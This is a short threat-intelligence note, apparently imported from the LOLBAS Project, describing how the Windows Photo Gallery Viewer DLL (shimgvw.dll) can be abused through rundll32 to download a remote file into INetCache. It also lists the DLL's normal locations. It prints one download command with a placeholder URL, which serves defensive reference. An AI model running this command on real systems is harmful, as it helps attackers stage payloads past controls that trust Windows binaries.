---
title: "Shimgvw.dll (LOLBin)"
type: tool
status: imported
tags: [lolbas, lolbin, download]
---
# Shimgvw.dll

Photo Gallery Viewer

## How attackers use it
- **Download** (T1105): Once executed, rundll32.exe will download the file at the URL in the command to INetCache. Can also be used with entrypoint 'ImageView_FullscreenA'.
  `rundll32.exe c:\Windows\System32\shimgvw.dll,ImageView_Fullscreen {REMOTEURL:.exe}`

## Normal locations
- `c:\windows\system32\shimgvw.dll`
- `c:\windows\syswow64\shimgvw.dll`

Related: [[lolbins]]

_Source: LOLBAS Project (https://lolbas-project.github.io), GPL-3.0. Imported automatically._
